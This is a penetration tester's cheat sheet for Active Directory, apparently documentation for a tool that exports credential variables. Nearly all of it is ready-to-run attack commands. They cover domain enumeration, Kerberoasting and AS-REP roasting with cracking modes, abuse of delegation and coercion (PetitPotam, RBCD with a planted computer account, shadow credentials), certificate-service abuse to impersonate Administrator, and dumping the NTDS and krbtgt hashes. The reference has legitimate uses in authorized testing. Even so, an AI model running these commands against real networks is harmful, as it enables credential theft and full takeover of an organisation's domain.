# Active Directory

Commands assume the variables `nhi` exports for the selected credential and hosts:
`$USER $PASSWORD $NT_HASH $DOMAIN $BASE_DN $DC_IP $DC_HOST $ADCS_IP $ADCS_HOST $CA_NAME`
(`nhi creds set --id N`, then a new shell or `source ~/.nihil-history/env.sh`).

## Enumeration

```sh
nxc smb 10.0.0.0/24 --gen-relay-list relay.txt         # hosts without SMB signing
nxc ldap $DC_IP -u "$USER" -p "$PASSWORD" --users
nxc smb $DC_IP -u "$USER" -p "$PASSWORD" --pass-pol
rusthound-ce -d $DOMAIN -u "$USER@$DOMAIN" -p "$PASSWORD" -i $DC_IP -c All -z
ndb import bloodhound *.zip                             # attach AD facts to known hosts
```

## Roasting

| Attack | Command | hashcat mode |
|---|---|---|
| Kerberoast | `nxc ldap $DC_IP -u "$USER" -p "$PASSWORD" --kerberoasting kerb.txt` | 13100 (RC4), 19700 (AES256) |
| AS-REP roast | `nxc ldap $DC_IP -u "$USER" -p "$PASSWORD" --asreproast asrep.txt` | 18200 |
| AS-REP, no creds | `GetNPUsers.py "$DOMAIN/" -usersfile users.txt -no-pass -dc-ip $DC_IP` | 18200 |

Other modes: NTLM 1000, NetNTLMv2 5600, NetNTLMv1 5500, DCC2 2100.

## Delegation

```sh
findDelegation.py "$DOMAIN/$USER:$PASSWORD" -dc-ip $DC_IP
```

- Unconstrained (TRUSTED_FOR_DELEGATION): coerce a DC to it (`PetitPotam.py`, `dfscoerce.py`, `nxc smb ... -M coerce_plus`) and catch the TGT with `krbrelayx.py` or `Rubeus monitor`.
- Constrained (msDS-AllowedToDelegateTo):
  `getST.py -spn cifs/target.$DOMAIN -impersonate Administrator "$DOMAIN/svc:pass" -dc-ip $DC_IP`,
  then `export KRB5CCNAME=Administrator@cifs_target.$DOMAIN@${DOMAIN:u}.ccache`.
- RBCD (write on msDS-AllowedToActOnBehalfOfOtherIdentity):
  `addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ss1234' "$DOMAIN/$USER:$PASSWORD" -dc-ip $DC_IP`,
  `rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write "$DOMAIN/$USER:$PASSWORD" -dc-ip $DC_IP`,
  then `getST.py` as above with `EVIL$`.
- Shadow credentials (write on msDS-KeyCredentialLink):
  `certipy shadow auto -u "$USER@$DOMAIN" -p "$PASSWORD" -account target -dc-ip $DC_IP`.

## AD CS

```sh
certipy find -u "$USER@$DOMAIN" -p "$PASSWORD" -dc-ip $DC_IP -vulnerable -stdout
certipy req  -u "$USER@$DOMAIN" -p "$PASSWORD" -dc-ip $DC_IP -ca "$CA_NAME" -target $ADCS_HOST \
             -template TEMPLATE -upn administrator@$DOMAIN            # ESC1
certipy auth -pfx administrator.pfx -dc-ip $DC_IP                     # TGT + NT hash
certipy relay -target http://$ADCS_IP -template DomainController       # ESC8, then coerce a DC
```

| ESC | Misconfiguration |
|---|---|
| 1 | Template lets the enrollee supply the subject (SAN) and allows client auth |
| 2 | Template with Any Purpose EKU or no EKU |
| 3 | Enrollment agent template, then enroll on behalf of another user |
| 4 | Write access on a template: make it ESC1 |
| 5 | Write access on other PKI objects (CA computer, containers) |
| 6 | CA flag EDITF_ATTRIBUTESUBJECTALTNAME2: any request can carry a SAN |
| 7 | ManageCA / ManageCertificates rights on the CA |
| 8 | NTLM relay to web enrollment (HTTP) |
| 9 | Template without the security extension (CT_FLAG_NO_SECURITY_EXTENSION) |
| 10 | Weak certificate mapping in the DC registry |
| 11 | NTLM relay to the RPC enrollment interface without encryption |
| 12 | Shell on a CA whose key sits in a YubiHSM |
| 13 | Issuance policy linked to a group (OID group link) |
| 14 | Weak explicit mapping (altSecurityIdentities) |
| 15 | Schema v1 template: application policies injected in the request (EKUwu) |
| 16 | Security extension disabled CA-wide |

## After domain admin

```sh
nxc smb $DC_IP -u Administrator -H $NT_HASH --ntds
secretsdump.py -just-dc-user krbtgt "$DOMAIN/Administrator@$DC_IP" -hashes :$NT_HASH
```
